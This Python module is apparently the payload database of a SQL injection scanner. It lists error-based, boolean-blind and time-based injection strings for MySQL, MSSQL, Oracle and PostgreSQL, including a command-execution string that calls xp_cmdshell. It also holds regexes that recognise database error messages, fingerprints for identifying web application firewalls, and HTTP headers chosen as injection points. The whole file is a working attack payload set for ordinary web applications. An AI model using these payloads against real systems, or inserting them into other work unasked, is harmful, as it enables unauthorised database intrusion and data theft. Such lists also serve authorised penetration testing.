from __future__ import annotations

from typing import Dict, List, Tuple

# ═══════════════════════════════════════════════════════════════
#   PAYLOAD DATABASE
# ═══════════════════════════════════════════════════════════════

# ── Error-based payloads ──────────────────────────────────────
ERROR_PAYLOADS: List[str] = [
    "'",
    "''",
    "`",
    '"',
    "\\",
    "';",
    "' OR '1'='1",
    "' OR '1'='1'--",
    "' OR '1'='1'/*",
    "' OR 1=1--",
    "' OR 1=1#",
    '" OR "1"="1',
    '" OR 1=1--',
    "1 OR 1=1",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' ORDER BY 3--",
    "1' GROUP BY 1,2--",
    "1 UNION SELECT NULL--",
    "1 UNION SELECT NULL,NULL--",
    "1 UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT 1,2,3--",
    "1;SELECT SLEEP(0)--",
    "'; EXEC xp_cmdshell('echo test')--",
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",
    "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),"
    "FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    "' AND ROW(1,1)>(SELECT COUNT(*),CONCAT(VERSION(),0x3a,FLOOR(RAND()*2))x "
    "FROM(SELECT 1 UNION SELECT 2)a GROUP BY x LIMIT 1)--",
    "' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects WHERE xtype='U'))--",
    "' AND (SELECT SUBSTRING(@@version,1,1))='M'--",
    "1 AND (SELECT * FROM (SELECT(SLEEP(0)))a)--",
    "')) OR (('x'='x",
    "' OR 'unusual'='unusual",
    "' OR ''='",
    "\" OR \"\"=\"",
    "';WAITFOR DELAY '0:0:0'--",
]

# ── Boolean-blind payload pairs ───────────────────────────────
BLIND_BOOL_PAIRS: List[Tuple[str, str]] = [
    ("' AND '1'='1",          "' AND '1'='2"),
    ("' AND 1=1--",           "' AND 1=2--"),
    ('" AND "1"="1',          '" AND "1"="2'),
    ("1 AND 1=1",             "1 AND 1=2"),
    ("1' AND '1'='1'--",      "1' AND '1'='2'--"),
    ("' OR 'x'='x",           "' OR 'x'='y"),
    ("1 OR 1=1",              "1 OR 1=2"),
    ("') AND ('1'='1",        "') AND ('1'='2"),
    ("1)) AND ((1=1",         "1)) AND ((1=2"),
    ("' AND ASCII(SUBSTRING((SELECT database()),1,1))>0--",
     "' AND ASCII(SUBSTRING((SELECT database()),1,1))>200--"),
    ("' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
     "' AND (SELECT COUNT(*) FROM information_schema.tables)<0--"),
]

# ── Time-based payloads ───────────────────────────────────────
TIME_PAYLOADS: List[Tuple[str, str]] = [
    ("' AND SLEEP(5)--",                        "MySQL"),
    ('" AND SLEEP(5)--',                        "MySQL"),
    ("1 AND SLEEP(5)",                          "MySQL"),
    ("'; WAITFOR DELAY '0:0:5'--",              "MSSQL"),
    ("1; WAITFOR DELAY '0:0:5'--",              "MSSQL"),
    ("' OR SLEEP(5)--",                         "MySQL"),
    ("1' AND SLEEP(5) AND '1'='1",              "MySQL"),
    ("' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", "MySQL"),
    ("1 AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",  "Oracle"),
    ("' AND 1=1 AND SLEEP(5)--",                "MySQL"),
    ("'; SELECT pg_sleep(5)--",                 "PostgreSQL"),
    ("1; SELECT pg_sleep(5)--",                 "PostgreSQL"),
    ("'; SELECT SLEEP(5)--",                    "MySQL"),
    ("1;DECLARE @v VARCHAR(100);SET @v=(SELECT TOP 1 name FROM master..sysdatabases);"
     "WAITFOR DELAY '0:0:5'--",                 "MSSQL"),
]

# ── DB error signatures ───────────────────────────────────────
DB_ERRORS: Dict[str, List[str]] = {
    "MySQL": [
        r"you have an error in your sql syntax",
        r"warning: mysql_",
        r"unclosed quotation mark after the character string",
        r"mysql_num_rows\(\)",
        r"supplied argument is not a valid mysql",
        r"mysql_fetch_array\(\)",
        r"call to undefined function mysql",
        r"error: table '[^']+' doesn't exist",
        r"\bsql syntax\b",
        r"com\.mysql\.jdbc",
        r"org\.hibernate",
        r"sql=select",
        r"check the manual that corresponds to your mysql",
        r"mysql server version for the right syntax",
        r"column count doesn't match",
    ],
    "MSSQL": [
        r"microsoft\s+sql\s+server",
        r"odbc\s+sql\s+server",
        r"odbc microsoft access",
        r"syntax error converting the nvarchar",
        r"unclosed quotation mark",
        r"\[microsoft\]\[odbc sql server driver\]",
        r"mssql_query\(\)",
        r"incorrect syntax near",
        r"conversion failed when converting",
        r"sqlsrv_query\(\)",
        r"com\.microsoft\.sqlserver",
        r"sqlexception",
        r"invalid column name",
        r"sql server.*error",
    ],
    "Oracle": [
        r"oracle error",
        r"oracle.*driver",
        r"warning.*oci_",
        r"quoted string not properly terminated",
        r"ora-\d{5}",
        r"oracle database",
        r"pl/sql",
        r"invalid identifier",
        r"from dual",
        r"sqlcode\s*=",
    ],
    "PostgreSQL": [
        r"postgresql.*error",
        r"warning.*pg_",
        r"valid postgresql result",
        r"npgsql\.",
        r"pg_query\(\)",
        r"pdo_pgsql",
        r"unterminated quoted string",
        r"syntax error at or near",
        r"error: column",
        r"psql.*error",
        r"pg_exec\(\)",
    ],
    "SQLite": [
        r"sqlite/sqlite",
        r"sqlite3::query",
        r"sqlite_fetch_array\(\)",
        r"sqlite error",
        r"system\.data\.sqlite",
        r"warning.*sqlite_",
        r"near \"\": syntax error",
        r"\[sqlite\]",
        r"sqlite_master",
    ],
    "DB2": [
        r"db2 sql error",
        r"com\.ibm\.db2",
        r"sqlcode=-",
        r"db2\s+jdbc",
        r"ibm_db2",
        r"cli driver.*db2",
    ],
    "Sybase": [
        r"sybase message",
        r"sybase.*driver",
        r"com\.sybase\.jdbc",
        r"incorrect syntax near",
        r"adaptive server",
        r"ase server",
    ],
    "Informix": [
        r"warning.*ifx_",
        r"informix",
        r"ifx_connect\(\)",
    ],
    "Firebird": [
        r"dynamic sql error",
        r"firebird",
        r"interbase",
    ],
}

# ── WAF signatures ────────────────────────────────────────────
WAF_SIGNATURES: Dict[str, List[str]] = {
    "Cloudflare":   ["cf-ray", "cloudflare", "__cfduid", "cf-cache-status"],
    "ModSecurity":  ["mod_security", "NOYB", "406 Not Acceptable", "mod_security2"],
    "AWS WAF":      ["x-amzn-requestid", "aws-waf", "x-amz-cf-id"],
    "Akamai":       ["akamai", "ak_bmsc", "akamai-origin-hop"],
    "Incapsula":    ["incap_ses", "visid_incap", "incapsula"],
    "F5 BIG-IP":    ["bigipserver", "TS01", "f5-bigip"],
    "Barracuda":    ["barra_counter_session", "barracuda"],
    "Sucuri":       ["x-sucuri-id", "sucuri"],
    "Imperva":      ["x-iinfo", "imperva"],
    "Reblaze":      ["rbzid", "reblaze"],
    "Wallarm":      ["wallarm", "x-wallarm"],
    "Fortiweb":     ["fortiweb", "fwbcookie"],
    "Radware":      ["radware", "x-sl-compstate"],
}

# ── Injection headers ─────────────────────────────────────────
INJECTABLE_HEADERS: List[str] = [
    "X-Forwarded-For",
    "X-Real-IP",
    "X-Originating-IP",
    "X-Remote-IP",
    "X-Remote-Addr",
    "X-Client-IP",
    "Referer",
    "User-Agent",
    "X-Custom-IP-Authorization",
    "X-Host",
    "True-Client-IP",
    "CF-Connecting-IP",
]


